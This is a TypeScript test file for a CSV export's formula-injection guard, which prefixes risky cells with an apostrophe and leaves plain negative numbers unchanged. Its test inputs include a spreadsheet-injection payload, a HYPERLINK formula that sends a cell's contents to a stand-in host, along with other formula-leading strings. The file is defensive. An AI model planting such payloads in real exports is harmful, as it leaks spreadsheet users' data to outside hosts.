// The CSV of a report table (contracts §91.3) has the formula guard of the server's exports (review L4 of
// §122): a text cell a spreadsheet would run as a formula (`=`, `+`, `-`, `@` first) gets a leading `'`,
// so a GL code's name, a group key or a title typed on the floor never executes on the manager's PC. A
// plain negative number (`-3`, `-12.50`) is a value, not a formula, and stays as it is — like `csvValue`.

import fc from "fast-check";
import { describe, expect, it } from "vitest";
import { formatCsv, guardFormula, reportCsvText } from "../src/report-data/table.ts";

describe("the formula guard of a report CSV (review L4)", () => {
  it("guardFormula: = + - @ first is guarded, a plain negative number is not", () => {
    for (const text of [
      '=HYPERLINK("http://x.example/?"&A1,"open")',
      "+1+1",
      "-2+3",
      "@SUM(A1)",
      "-",
      "--1",
      "-a",
      "+5",
      "-1e5",
      "-1,5",
    ]) {
      expect(guardFormula(text), text).toBe(`'${text}`);
    }
    for (const text of [
      "-3",
      "-12.50",
      "-0.5",
      "-0",
      "3",
      "12.50",
      "2026-09",
      "6100",
      "",
      "a=b",
      " =1",
      "x-",
      "'=1",
      "é",
    ]) {
      expect(guardFormula(text), text).toBe(text);
    }
  });

  it("formatCsv writes a guarded cell, quoted when it needs quotes, in every delimiter", () => {
    expect(formatCsv([["GL", '=HYPERLINK("x")']])).toBe('GL,"\'=HYPERLINK(""x"")"\r\n');
    expect(formatCsv([["a", "=1"]], ";")).toBe("a;'=1\r\n");
    expect(formatCsv([["a", "@x"]], "\t")).toBe("a\t'@x\r\n");
    expect(formatCsv([["+1,5", "-2"]])).toBe('"\'+1,5",-2\r\n');
    // a header is a text too
    expect(formatCsv([["=h", "-1.5", "-x"]])).toBe("'=h,-1.5,'-x\r\n");
  });

  it("a report table's CSV keeps its numbers and guards its words", () => {
    const text = reportCsvText({
      columns: ["Name", "Spent"],
      rows: [["shown", "shown"]],
      csv: {
        columns: ["Name", "Spent"],
        rows: [
          ['=HYPERLINK("x")', "-200.00"],
          ["Plain", "1200.50"],
          ["+cmd", "0.00"],
        ],
      },
    });
    expect(text).toBe(
      '﻿Name,Spent\r\n"\'=HYPERLINK(""x"")",-200.00\r\nPlain,1200.50\r\n\'+cmd,0.00\r\n',
    );
  });

  it("property: the file holds every cell guarded, none that a spreadsheet would run as a formula", () => {
    // a small RFC 4180 reader: the cells the file really holds
    const read = (text: string, delimiter: string): string[][] => {
      const out: string[][] = [];
      let row: string[] = [];
      let cell = "";
      let quoted = false;
      for (let i = 0; i < text.length; i++) {
        const ch = text[i] as string;
        if (quoted) {
          if (ch === '"' && text[i + 1] === '"') {
            cell += '"';
            i += 1;
          } else if (ch === '"') quoted = false;
          else cell += ch;
        } else if (ch === '"') quoted = true;
        else if (ch === delimiter) {
          row.push(cell);
          cell = "";
        } else if (ch === "\r" && text[i + 1] === "\n") {
          row.push(cell);
          out.push(row);
          row = [];
          cell = "";
          i += 1;
        } else cell += ch;
      }
      return out;
    };
    const cell = fc.oneof(
      fc.string({ unit: fc.constantFrom("a", "=", "+", "-", "@", "1", "0", ".", ",", '"', " ") }),
      fc.integer({ min: -5000, max: 5000 }).map((n) => String(n / 100)),
    );
    fc.assert(
      fc.property(
        fc.array(fc.array(cell, { minLength: 2, maxLength: 4 }), { minLength: 1, maxLength: 5 }),
        fc.constantFrom<"," | ";" | "\t">(",", ";", "\t"),
        (rows, delimiter) => {
          const held = read(formatCsv(rows, delimiter), delimiter);
          expect(held).toEqual(rows.map((r) => r.map(guardFormula)));
          for (const value of held.flat()) {
            if (/^[=+@]/.test(value)) throw new Error(`a formula in the file: ${value}`);
            if (value.startsWith("-") && !/^-\d+(\.\d+)?$/.test(value))
              throw new Error(`a formula in the file: ${value}`);
          }
        },
      ),
      { numRuns: 400 },
    );
  });
});
